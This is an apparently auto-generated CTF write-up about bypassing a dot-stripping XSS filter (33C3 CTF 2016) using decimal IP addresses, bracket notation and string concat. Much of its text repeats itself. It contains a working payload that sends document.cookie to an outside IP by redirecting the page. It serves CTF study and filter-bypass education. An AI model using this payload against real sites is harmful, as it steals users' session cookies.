# CTF Web - Advanced Client-Side Attacks - XSS Dot-Filter Bypass via Decimal IP and Bracket Notation (33C3 CTF 2016)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42C1FE16072451D8`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#xss-dot-filter-bypass-via-decimal-ip-and-bracket-notation-33c3-ctf-2016
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(yoso): When an XSS filter strips dots from URLs (blocking attacker.com and document.cookie), bypass using: (1) Convert IP addresses to decimal format ({target_ip} → single integer), eliminating all dots from the URL. (2) Use JavaScript bracket notation for property access: window["location"], document["cookie"]. (3) Use "str"["concat"]() instead of the + operator for string concatenation.

## Concept

Apply the documented XSS Dot-Filter Bypass via Decimal IP and Bracket Notation (33C3 CTF 2016) technique when a challenge shows the same pattern.

## Objective

Apply the documented XSS Dot-Filter Bypass via Decimal IP and Bracket Notation (33C3 CTF 2016) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed.

## Indicators

- (yoso): When an XSS filter strips dots from URLs (blocking attacker.com and document.cookie), bypass using: (1) Convert IP addresses to decimal format ({target_ip} → single integer
- XSS Dot-Filter Bypass via Decimal IP and Bracket Notation (33C3 CTF 2016)

## Phases

### analysis: Recognize XSS Dot-Filter Bypass via Decimal IP and Bracket Notation (33C3 CTF 2016)

(yoso): When an XSS filter strips dots from URLs (blocking attacker.com and document.cookie), bypass using: (1) Convert IP addresses to decimal format ({target_ip} → single integer), eliminating all dots from the URL. (2) Use JavaScript bracket notation for property access: window["location"], document["cookie"]. (3) Use "str"["concat"]() instead of the + operator for string concatenation.

### exploitation: XSS Dot-Filter Bypass via Decimal IP and Bracket Notation (33C3 CTF 2016)

Apply the documented xss dot-filter bypass via decimal ip and bracket notation (33c3 ctf 2016) technique with challenge-specific parameters and inspect the result.

Documented artifact:

  window["location"] = "http://1551576387/"["concat"](document["cookie"])

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#xss-dot-filter-bypass-via-decimal-ip-and-bracket-notation-33c3-ctf-2016

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
